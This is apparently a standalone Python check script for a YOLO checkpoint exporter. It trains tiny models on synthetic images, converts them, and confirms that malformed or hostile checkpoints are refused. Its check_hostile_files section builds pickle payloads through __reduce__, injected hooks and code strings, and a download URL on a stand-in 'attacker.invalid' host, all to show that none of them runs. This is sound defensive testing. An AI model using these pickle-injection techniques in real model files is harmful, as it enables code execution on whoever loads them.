"""Check the convert step on models that ultralytics trains here, as a user does. pytest does not collect this file, because
CI does not have the environment of export-env/. Run it in that environment, on one thread, in about a minute:

    uv run --project export-env --no-sync python tests/check_convert.py temp/check-convert

It trains on made pictures with random weights, and it needs no download. The folder must be new.
"""

import os
import shutil
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parents[1]))

from ultralytics_exporter.export.convert import configure_upstream, convert, load, read_model  # noqa: E402

CLASSES = {0: "mouse", 1: "no"}
POINTS = ["snout", "left ear", "tail"]
SECRET = "folder-of-the-user"


def train(work: Path, model: str, extra: str = "", label: str = "") -> Path:
    """Train one epoch and return the training folder."""
    import cv2
    import numpy as np
    from ultralytics import YOLO

    data = work / SECRET / model
    for folder in ("images", "labels"):
        (data / folder).mkdir(parents=True)
    for i in range(4):
        image = np.full((160, 160, 3), 90, np.uint8)
        cv2.rectangle(image, (40, 40), (110, 110), (0, 60 * i, 255), -1)
        cv2.imwrite(str(data / "images" / f"{i}.png"), image)
        (data / "labels" / f"{i}.txt").write_text(f"{i % 2} 0.47 0.47 0.44 0.44{label}\n")
    (data / "data.yaml").write_text(f"path: {data.as_posix()}\ntrain: images\nval: images\nnames: {CLASSES}\n{extra}")
    trainer = YOLO(f"{model}.yaml", verbose=False)
    trainer.train(data=str(data / "data.yaml"), epochs=1, imgsz=160, batch=2, workers=0, device="cpu", plots=False, val=False,
                  amp=False, project=str(work / "runs"), name=model, verbose=False)  # fmt: skip
    return work / "runs" / model


def refused(source: Path, out: Path, message: str) -> None:
    try:
        convert(source, out, "refused")
    except ValueError as error:
        assert message in str(error), error
        assert not any(out.iterdir()), "a refused model left a file"
        print("refused:", str(error)[:110])
    else:
        raise AssertionError(f"{source} was not refused")


class Call:
    """A stand-in for a hostile file: a full pickle load of it calls `function` with `args`."""

    def __init__(self, function, *args):
        self.call = function, args

    def __reduce__(self):
        return self.call


def check_hostile_files(work: Path, trained: Path) -> None:
    """Prepared files: nothing in them runs, and they open no file and no address."""
    import numpy as np
    import torch
    from ultralytics.nn.tasks import DetectionModel
    from ultralytics.utils import checks

    from ultralytics_exporter.export.compare import compare

    empty, marker = work / "refused", work / "marker"
    attack = Call(open, str(marker), "w")

    def prepared(name: str, **changes) -> Path:
        content = torch.load(trained, weights_only=False)  # A file that this script made.
        content["ema"] = None
        first = content["model"].model[0]
        first._forward_pre_hooks[7] = changes.pop("hook", None) or torch.nn.Identity
        first.forward = changes.pop("forward", None) or torch.nn.Identity
        content["model"].yaml.update(changes.pop("yaml", {}))
        content["model"].names = changes.pop("names", content["model"].names)
        torch.save({**content, **changes}, work / name)
        return work / name

    # The model is good, and the hostile parts are not in the result.
    hostile = prepared("hook.pt", hook=attack, forward=attack, extra=attack, train_args={"imgsz": 160, "data": "https://attacker.invalid/planted.py."})
    model = load(hostile)
    first = model.model.model[0]
    assert not first._forward_pre_hooks and "forward" not in vars(first) and model.overrides["data"] is None
    files, _ = convert(hostile, work / "out", "hook", precisions=("fp32",))
    compare(model, files["fp32"], np.full((160, 160, 3), 90, np.uint8), 160, 3)

    layer = [[-1, 1, "TorchVision", [512, "mobilenet_v3_small", "DEFAULT", True, 2]]]
    refused(prepared("layer.pt", yaml={"backbone": layer}), empty, "has the layer TorchVision")
    code = f"nn.SiLU() if open({str(marker)!r}, 'w') else 0"
    refused(prepared("activation.pt", yaml={"activation": code}), empty, "has the activation")
    model = load(prepared("relu.pt", yaml={"activation": "nn.ReLU()"}))
    assert isinstance(model.model.model[0].act, torch.nn.ReLU)
    refused(prepared("size.pt", yaml={"nc": attack}), empty, "cannot read")
    for name, content in {
        "code.pt": {"model": attack},
        "opens.pt": {"model": Call(DetectionModel, str(work / SECRET / "yolo26n" / "data.yaml"))},
        "builds.pt": {"model": Call(DetectionModel, {"nc": 1, "backbone": layer, "head": []})},
    }.items():
        torch.save(content, work / name)
        refused(work / name, empty, "cannot read")
    weight = torch.nn.Parameter(torch.zeros(3))
    for name, value in (("bias", weight), ("weight", None), ("weight", weight)):  # An extra, a missing and a wrong weight.
        content = torch.load(trained, weights_only=False)
        content["ema"], content["model"].model[0].conv._parameters[name] = None, value
        torch.save(content, work / "weights.pt")
        refused(work / "weights.pt", empty, "cannot read")
    torch.jit.script(torch.nn.Linear(2, 2)).save(work / "script.pt")
    refused(work / "script.pt", empty, "cannot read")
    try:
        read_model(load(prepared("names.pt", names={})))
    except ValueError as error:
        print("refused:", error)
    else:
        raise AssertionError("a model with no class names was not refused")
    try:
        checks.check_file("https://attacker.invalid/planted.py.")
    except PermissionError:
        pass
    else:
        raise AssertionError("ultralytics can download")
    assert not marker.exists(), "the code of a checkpoint ran"
    assert not list(Path.cwd().glob("planted*"))


def main(work: Path) -> None:
    work.mkdir(parents=True)
    configure_upstream(work)
    import torch

    torch.set_num_threads(1)
    points = "".join(f" {x} 0.4 2" for x in (0.3, 0.5, 0.6))
    names = {i: POINTS for i in CLASSES}
    runs = {
        "yolo26n": train(work, "yolo26n"),
        "yolov10n": train(work, "yolov10n"),
        "yolo26n-pose": train(work, "yolo26n-pose", f"kpt_shape: [3, 3]\nkpt_names: {names}\n", points),
    }
    for name, run in runs.items():
        before = {p: p.stat().st_mtime_ns for p in run.rglob("*")}
        files, facts = convert(run, work / "out", name)
        assert {p: p.stat().st_mtime_ns for p in run.rglob("*")} == before, "the training folder changed"
        assert facts["classes"] == list(CLASSES.values()) and facts["input"][2] == [3, 3, 160, 160], facts
        assert facts["points"] == (["snout", "left_ear", "tail"] if name == "yolo26n-pose" else None), facts
        assert facts["output"][2][2] == (15 if name == "yolo26n-pose" else 6), facts
        for path in files.values():
            data = path.read_bytes()
            assert SECRET.encode() not in data and os.environ.get("USERNAME", SECRET).encode() not in data, f"{path.name}: private data"
        print("converted:", name, facts["output"], [p.name for p in files.values()])

    # Ultralytics selects another model class for a file with this name.
    odd = Path(shutil.copy(runs["yolo26n"] / "weights" / "best.pt", work / "yoloe-worldv2.pt"))
    assert convert(odd, work / "out", "odd", precisions=("fp32",))[1]["classes"] == list(CLASSES.values())

    empty = work / "refused"
    refused(train(work, "yolo11n"), empty, "needs NMS")
    refused(work / SECRET, empty, "weights/best.pt")
    (work / "damaged.pt").write_bytes(b"not a checkpoint")
    refused(work / "damaged.pt", empty, "cannot read")
    for content in (torch.zeros(3), [1], torch.nn.Linear(2, 2), {"model": torch.nn.Linear(2, 2)}):
        torch.save(content, work / "other.pt")
        refused(work / "other.pt", empty, "cannot read")
    shutil.make_archive(str(work / "archive"), "zip", work / SECRET / "yolo26n" / "labels")
    refused(Path(shutil.move(work / "archive.zip", work / "archive.pt")), empty, "cannot read")
    check_hostile_files(work, runs["yolo26n"] / "weights" / "best.pt")
    print("all checks passed")


if __name__ == "__main__":
    main(Path(sys.argv[1]).resolve())
